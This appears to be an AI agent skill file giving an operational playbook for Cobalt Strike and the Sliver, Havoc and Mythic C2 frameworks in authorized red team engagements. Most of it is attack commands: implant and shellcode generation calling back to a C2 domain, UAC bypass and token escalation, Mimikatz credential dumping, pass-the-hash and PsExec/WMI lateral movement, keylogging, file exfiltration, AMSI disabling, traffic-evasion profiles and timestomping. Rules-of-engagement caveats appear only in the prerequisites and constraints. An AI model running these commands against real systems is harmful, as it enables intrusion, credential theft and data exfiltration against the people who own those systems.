---
name: cobalt-strike-guide
description: >
  Cobalt Strike (or alternative C2: Sliver, Havoc, Mythic) framework usage,
  listener setup, beacon generation, malleable C2 profiles, lateral movement
  via beacon, privilege escalation, data exfiltration, and operational security
  considerations. Use when using C2 frameworks for red team operations.
---

# C2 Framework Guide

## Purpose

Provide a practical reference for deploying and operating Command and Control
(C2) frameworks during authorized red team engagements. Covers Cobalt Strike
as the primary reference with equivalent commands for open-source alternatives
(Sliver, Havoc, Mythic). Includes listener configuration, payload generation,
post-exploitation, lateral movement, and OPSEC considerations.

## Prerequisites

- Authorized red team engagement with C2 usage explicitly approved in the ROE
- Licensed Cobalt Strike installation or approved open-source alternative
- External infrastructure (redirectors, domain fronting) configured per engagement plan
- SSL/TLS certificates for encrypted C2 channels
- Domain categorization completed for C2 domains (if applicable)
- Understanding of the target environment network topology
- Malleable C2 profile reviewed and customized for the engagement

## Core Workflow

### Phase 1 -- Infrastructure Setup and Listener Configuration

Prepare C2 infrastructure and configure listeners.

**Cobalt Strike:**
1. Start the team server:
   ```
   ./teamserver <external-ip> <password> <malleable-profile.profile>
   ```
2. Connect the Cobalt Strike client to the team server.
3. Create an HTTPS listener:
   - Listeners > Add > Beacon HTTPS
   - Set host, port, and HTTPS certificate
4. Create an SMB listener for internal pivoting:
   - Listeners > Add > Beacon SMB
   - Set pipe name to blend with legitimate traffic

**Sliver (open-source alternative):**
1. Start the Sliver server:
   ```
   sliver-server
   ```
2. Generate and start an HTTPS listener:
   ```
   https --lhost 0.0.0.0 --lport 443 --domain c2.example.com \
     --cert /path/to/cert.pem --key /path/to/key.pem
   ```
3. Create a named pipe listener for pivoting:
   ```
   named-pipe --pipe-name legit-pipe
   ```

**Havoc (open-source alternative):**
1. Start the Havoc teamserver:
   ```
   ./havoc server --profile havoc.yaotl
   ```
2. Configure listeners in the profile YAML before starting.

**Mythic (open-source alternative):**
1. Install and start Mythic:
   ```
   ./mythic-cli start
   ```
2. Install a C2 profile and payload type via the web UI.

### Phase 2 -- Beacon/Implant Generation

Generate payloads tailored to the target environment.

**Cobalt Strike:**
1. Generate a staged HTTPS payload:
   - Attacks > Packages > Windows Executable (S)
   - Select HTTPS listener, output as exe or DLL
2. Generate a stageless payload for better OPSEC:
   - Attacks > Packages > Windows Executable (S) > Raw
3. Generate PowerShell one-liner:
   - Attacks > Web Drive-by > Scripted Web Delivery
4. Generate shellcode for custom loaders:
   - Attacks > Packages > Payload Generator > Raw

**Sliver:**
1. Generate an implant:
   ```
   generate --http c2.example.com:443 --os windows --arch amd64 \
     --format exe --save /tmp/implant.exe
   ```
2. Generate shellcode:
   ```
   generate --http c2.example.com:443 --os windows --arch amd64 \
     --format shellcode --save /tmp/implant.bin
   ```
3. Generate a stager:
   ```
   stage-listener --url tcp://0.0.0.0:8443 --profile implant-profile
   ```

**Payload OPSEC considerations:**
- Use custom loaders to inject shellcode into legitimate processes
- Sign payloads with valid code-signing certificates when available
- Test payloads against target AV/EDR in a lab before deployment
- Use sleep and jitter settings appropriate for the operation tempo

### Phase 3 -- Post-Exploitation and Privilege Escalation

Operate within compromised systems to escalate privileges.

**Cobalt Strike beacon commands:**
1. Gather system information:
   ```
   sysinfo
   whoami /all
   net localgroup administrators
   ```
2. List running processes and identify security products:
   ```
   ps
   ```
3. Escalate privileges using built-in exploits:
   ```
   elevate uac-token-duplication <listener>
   elevate svc-exe <listener>
   ```
4. Run Mimikatz for credential harvesting:
   ```
   logonpasswords
   hashdump
   ```
5. Kerberos ticket operations:
   ```
   kerberos_ticket_use /path/to/ticket.kirbi
   kerberos_ticket_purge
   ```

**Sliver equivalent commands:**
1. Gather information:
   ```
   info
   whoami
   ps
   ```
2. Execute assemblies in-memory:
   ```
   execute-assembly /path/to/SharpUp.exe audit
   execute-assembly /path/to/Rubeus.exe triage
   ```
3. Impersonate tokens:
   ```
   impersonate <username>
   getsystem
   ```

### Phase 4 -- Lateral Movement

Move through the network using beacon capabilities.

**Cobalt Strike:**
1. Lateral movement via PsExec:
   ```
   jump psexec64 <target> <smb-listener>
   ```
2. Lateral movement via WMI:
   ```
   jump wmi <target> <listener>
   ```
3. Lateral movement via WinRM:
   ```
   jump winrm64 <target> <listener>
   ```
4. Pass-the-hash for lateral movement:
   ```
   pth DOMAIN\user <ntlm-hash>
   ```
5. Remote execution without deploying a beacon:
   ```
   remote-exec psexec <target> <command>
   remote-exec wmi <target> <command>
   ```
6. Use SMB beacons for internal chaining to reduce external traffic:
   ```
   link <target> <pipe-name>
   ```

**Sliver:**
1. Pivot through compromised hosts:
   ```
   pivots tcp --bind 0.0.0.0 --lport 9050
   ```
2. Use SOCKS proxy for tool routing:
   ```
   socks5 start --port 1080
   ```

### Phase 5 -- Malleable C2 Profiles and Evasion

Configure traffic profiles to evade network detection.

1. Customize the Malleable C2 profile to mimic legitimate traffic:
   ```
   set sleeptime "60000";
   set jitter    "37";
   set useragent "Mozilla/5.0 (Windows NT 10.0; Win64; x64) ...";
   set data_jitter "100";

   http-get {
       set uri "/api/v1/updates /api/v1/status";
       client {
           header "Accept" "application/json";
           metadata {
               base64url;
               prepend "session=";
               header "Cookie";
           }
       }
       server {
           header "Content-Type" "application/json";
           output {
               base64url;
               print;
           }
       }
   }
   ```
2. Validate the profile before use:
   ```
   ./c2lint malleable.profile
   ```
3. Key OPSEC settings in the profile:
   ```
   set host_stage "false";           # Disable staging
   set pipename "\\msagent_##";      # Blend with legitimate pipes
   set tcp_port "8080";
   set spawnto_x86 "%windir%\\syswow64\\dllhost.exe";
   set spawnto_x64 "%windir%\\sysnative\\dllhost.exe";
   ```
4. Use process injection carefully -- prefer fork-and-run alternatives:
   ```
   set amsi_disable "true";
   ```

### Phase 6 -- Data Collection and Exfiltration

Gather and exfiltrate target data through C2 channels.

1. Download files through the beacon:
   ```
   download C:\Users\target\Documents\sensitive.docx
   ```
2. Take screenshots:
   ```
   screenshot
   printscreen
   ```
3. Log keystrokes:
   ```
   keylogger
   ```
4. Browse the file system:
   ```
   ls C:\Users\target\Desktop
   ```
5. For large file exfiltration, use chunked downloads or external channels:
   ```
   # Compress before download
   shell powershell Compress-Archive -Path C:\data -DestinationPath C:\temp\data.zip
   download C:\temp\data.zip
   ```
6. Use SOCKS proxy to access internal resources through the beacon:
   ```
   socks 1080
   ```
   Then configure proxychains on the attack host.

### Phase 7 -- Operational Security (OPSEC)

Maintain stealth and avoid detection throughout the engagement.

1. Use appropriate sleep and jitter values:
   - Initial access: high sleep (300s+), high jitter (50%+)
   - Active operation: moderate sleep (30-60s), moderate jitter (20-40%)
   - Time-sensitive actions: low sleep, return to high immediately after
2. Vary callback times and avoid beaconing on exact intervals.
3. Use named pipes and SMB beacons for internal movement to reduce external C2 traffic.
4. Avoid running commands that trigger common EDR detections:
   - Prefer BOFs (Beacon Object Files) over fork-and-run
   - Use inline execution where possible
   - Avoid `cmd.exe` and `powershell.exe` when alternatives exist
5. Rotate C2 infrastructure if burned -- use redirectors to protect the team server.
6. Monitor beacon health and kill beacons that may be under investigation.
7. Use timestomping on dropped files:
   ```
   timestomp C:\temp\payload.exe C:\Windows\System32\kernel32.dll
   ```

## Quick Reference

| Task | Cobalt Strike | Sliver |
|------|---------------|--------|
| Start server | `./teamserver IP PASS profile` | `sliver-server` |
| Generate payload | Attacks > Packages | `generate --http HOST` |
| System info | `sysinfo` | `info` |
| Process list | `ps` | `ps` |
| Credential dump | `logonpasswords` | `execute-assembly Mimikatz` |
| Lateral (PsExec) | `jump psexec64 TGT LIS` | `psexec -s TGT` |
| Lateral (WMI) | `jump wmi TGT LIS` | N/A (use execute-assembly) |
| File download | `download PATH` | `download PATH` |
| Screenshot | `screenshot` | `screenshot` |
| SOCKS proxy | `socks PORT` | `socks5 start --port PORT` |
| Sleep config | `sleep SEC JITTER` | (configured at generation) |
| Kill beacon | `exit` | `kill SESSION` |

## Constraints

- C2 framework usage must be explicitly authorized in the Rules of Engagement
- Never deploy C2 implants outside the defined scope
- Use encryption for all C2 communications -- never use plaintext HTTP in production
- Ensure implant kill dates are set to prevent post-engagement persistence
- Remove all implants and persistence mechanisms during engagement cleanup
- C2 infrastructure (team server, redirectors) must be hardened against third-party compromise
- Log all C2 activity for the engagement report and deconfliction
- Beacon sleep times should be realistic to avoid detection and reduce network noise
- Test all payloads in a controlled environment before deploying to target
- Malleable profiles must be validated with c2lint before use
- Never exfiltrate data outside approved channels or store it on unapproved systems
- Cobalt Strike requires a valid license -- do not use cracked or pirated versions
